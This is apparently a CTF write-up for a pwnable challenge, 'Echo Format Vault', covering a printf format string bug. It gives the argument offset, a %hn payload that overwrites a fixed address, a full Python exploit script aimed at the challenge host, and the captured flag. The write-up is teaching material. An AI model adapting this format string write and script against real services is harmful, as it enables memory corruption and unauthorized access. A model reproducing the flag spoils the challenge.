# Echo Format Vault — Write-up

- **Event:** BlackHat India CTF
- **Category:** Pwnable
- **Difficulty:** Expert (1000 pts)
- **Target:** Aether Secure Echo Vault v1.4 (`212.2.248.41:32459`)
- **Flag:** `BlackHatIndia{echo_format_vault_25a1270faa1c_8efde34a}`

## Challenge

The service runs an echo diagnostic service:
```text
=========================================
     Aether Secure Echo Vault v1.4       
=========================================
[DEBUG] Target auth_level address: 0x40408c
[*] Enter telemetry packet for reflection:
> 
```
It requires setting `auth_level` at `0x40408c` to `0x1337` (4919).

## Vulnerability & Exploitation

The service prints user input via a direct format string vulnerability (`printf(buf)`).
Probing the stack with `%p` reveals that the input buffer starts at **format argument 6**.

To write `0x1337` (4919) to `0x40408c`:
1. Use `%4919c` to print 4919 bytes.
2. Direct the write via `%8$hn` (half-word write of 2 bytes).
3. Pad the format string to exactly 16 bytes (filling 64-bit argument slots 6 and 7).
4. Place the target address `0x40408c` in slot 8 (bytes 16–23).

### Payload Layout

```text
Bytes 00-10: %4919c%8$hn (11 bytes)
Bytes 11-15: AAAAA       (5 bytes padding -> 16 bytes total, occupying slots 6 and 7)
Bytes 16-23: \x8c\x40\x40\x00\x00\x00\x00\x00 (Slot 8 address: 0x40408c)
```

### Exploit Script

```python
import socket, struct

fmt = b"%4919c%8$hn"
fmt += b"A" * (16 - len(fmt))  # Pad to 16 bytes (slots 6 & 7)
addr = struct.pack("<Q", 0x40408c)  # Slot 8
payload = fmt + addr + b"\n"

s = socket.create_connection(("212.2.248.41", 32459))
s.recv(1024)
s.sendall(payload)

resp = b""
while True:
    chunk = s.recv(4096)
    if not chunk: break
    resp += chunk
    if b"BlackHat" in resp: break

print(resp.decode(errors="ignore"))
s.close()
```

### Result

```text
[*] Current auth_level status: 0x1337

[+] SOVEREIGN CLEARANCE GRANTED: BlackHatIndia{echo_format_vault_25a1270faa1c_8efde34a}
```
